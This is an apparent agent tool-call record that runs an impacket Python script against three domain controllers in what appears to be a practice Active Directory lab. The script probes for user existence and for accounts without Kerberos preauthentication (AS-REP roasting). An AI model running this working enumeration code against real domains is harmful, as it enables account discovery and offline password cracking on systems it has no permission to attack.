# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"python3 - \u003c\u003c'PY'\nfrom impacket.krb5.kerberosv5 import getKerberosTGT\nfrom impacket.krb5.types import Principal\nfor realm,ip in [('SEVENKINGDOMS.LOCAL','192.168.56.10'),('NORTH.SEVENKINGDOMS.LOCAL','192.168.56.11'),('ESSOS.LOCAL','192.168.56.12')]:\n    print('='*20, realm)\n    for u in ['administrator','jon.snow','thisuserdoesnotexist123']:\n        try:\n            tgt=getKerberosTGT(Principal(u,''), '', realm, None, None, None, None, kdcHost=ip, requestPAC=False)\n            print(f'  {u}: SUCCESS(no preauth) tgt_len={len(tgt[1]) if tgt and tgt[1] else None}')\n        except Exception as e:\n            code=None; msg=''\n            try: code=e.getErrorCode()\n            except Exception: pass\n            try: msg=e.getErrorString()\n            except Exception: msg=str(e)[:80]\n            print(f'  {u}: {type(e).__name__} code={code} {msg}')\nPY","timeout":120},"identifier":"kerberos_enum_debug"}
```

